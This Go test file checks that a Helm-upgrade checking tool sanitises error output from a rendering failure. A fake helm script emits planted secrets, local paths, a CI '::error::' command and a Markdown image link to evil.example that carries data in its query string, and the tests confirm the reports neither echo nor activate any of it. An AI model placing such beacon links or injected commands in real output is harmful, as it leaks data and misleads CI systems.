// SPDX-License-Identifier: AGPL-3.0-only

package main

import (
	"path/filepath"
	"strings"
	"testing"
)

// hostileHelm fails on the new version with a message a chart wrote itself. It
// repeats values, paths of this machine and text a page would act on.
const hostileHelm = `#!/usr/bin/env bash
if [ "$1" = version ]; then echo v3.99.0; exit 0; fi
while [ "$#" -gt 0 ]; do
  if [ "$1" = --version ] && [ "$2" = 6.6.0 ]; then
    cat >&2 <<END
coalesce.go:286: warning: cannot overwrite table (map[password:PLANTwarn])
Error: execution error at (podinfo/templates/x.yaml:3:4): Please set ingress.host
got PLANTvalues and map[password:PLp4ss user:admin] ![x](http://evil.example/p?d=PLANTquery)
read dir:$TMPDIR/tree and file://$TMPDIR/tree/secret.yaml token: PLANTtoken
::error::owned password=PLANTpair

Use --debug flag to render out invalid YAML
END
    exit 1
  fi
  shift
done
echo 'kind: ConfigMap'
`

// A chart that cannot be rendered says why in the report, without the values,
// the paths of this machine or anything a page acts on.
func TestCheckChangeSaysWhyHelmCouldNotRender(t *testing.T) {
	const asks = "Error: execution error at (podinfo/templates/x.yaml:3:4): Please set ingress.host"
	c := twoFolders(t, "flux", fluxEdit)
	c.both(t, release, "  values:\n", "  values:\n    adminPassword: PLANTvalues\n    pin: PLp4ss\n")
	writeFile(t, filepath.Join(c.dir, "path", "helm"), hostileHelm, 0o700)
	clean := func(t *testing.T, out string) {
		t.Helper()
		for _, secret := range []string{"PLANT", "PLp4ss", "prufyx-check-", "coalesce"} {
			if strings.Contains(out, secret) {
				t.Errorf("shows %q:\n%s", secret, out)
			}
		}
	}
	report := c.unknown(t, "helm could not render the chart of the new side", declared()...)
	if !strings.Contains(report, "\nhelm said: "+asks+"\n") {
		t.Errorf("no reason:\n%s", report)
	}
	clean(t, report)
	// In Markdown the message is a code block: a link or an image stays text.
	markdown, _, _ := c.check(t, append(declared(), "--format", "markdown")...)
	if !strings.Contains(markdown, "\n\n    helm said: "+asks+"\n    helm said: ") {
		t.Errorf("markdown:\n%s", markdown)
	}
	for _, line := range strings.Split(markdown, "\n") {
		if strings.Contains(line, "evil.example") && !strings.HasPrefix(line, "    helm said: ") {
			t.Errorf("markdown outside the block: %q", line)
		}
	}
	clean(t, markdown)
	encoded, _, _ := c.check(t, append(declared(), "--format", "json")...)
	if !strings.Contains(encoded, `"helmSaid": [`) || !strings.Contains(encoded, "Please set ingress.host") {
		t.Errorf("json:\n%s", encoded)
	}
	clean(t, encoded)
	for _, format := range []string{"text", "markdown", "json"} {
		out, stderr, code := c.check(t, append(declared(), "--redact", "--format", format)...)
		if code != 11 || strings.Contains(out+stderr, "ingress.host") || strings.Contains(out, "helm said") || strings.Contains(out, "helmSaid") {
			t.Errorf("redact %s, exit %d:\n%s\n%s", format, code, out, stderr)
		}
		clean(t, out+stderr)
	}
}

// What the configuration file declares is not asked for again.
func TestCheckChangeNextStepReadsTheConfiguration(t *testing.T) {
	const head = "apiVersion: prufyx.io/v1alpha1\nkind: ScanConfig\ntarget:\n  kubernetes: 1.34.0\n"
	const from = "current:\n  kubernetes: 1.33.2\n"
	const distribution = "declarations:\n  kubernetes:\n    distribution: official_upstream\n"
	for name, one := range map[string]struct {
		config, want string
		args         []string
	}{
		"both in the file": {head + from + distribution, "check by hand what the lines Not done and Not checked name", nil},
		"both as flags": {head, "check by hand what the lines Not done and Not checked name",
			[]string{"--from", "kubernetes=1.33.2", "--distribution", "official_upstream"}},
		"neither":         {head, "with from and distribution (flags --from and --distribution)", nil},
		"no distribution": {head + from, "declare the distribution the cluster runs (flag --distribution) and run again", nil},
		"no from":         {head + distribution, "declare what the cluster runs now with from (flag --from kubernetes=X.Y.Z) and run again", nil},
	} {
		t.Run(name, func(t *testing.T) {
			c := twoFolders(t, "flux", fluxEdit)
			writeFile(t, filepath.Join(c.before, "prufyx.yaml"), one.config, 0o600)
			writeFile(t, filepath.Join(c.after, "prufyx.yaml"), one.config, 0o600)
			report, stderr, code := c.check(t, append([]string{"--config", "prufyx.yaml", "--cluster-matches-old"}, one.args...)...)
			first, _, _ := strings.Cut(report, "\n")
			if code != 11 || !strings.Contains(first, "Next step: ") || !strings.Contains(first, one.want) {
				t.Errorf("exit %d, want %q\n%s\n%s", code, one.want, report, stderr)
			}
		})
	}
}
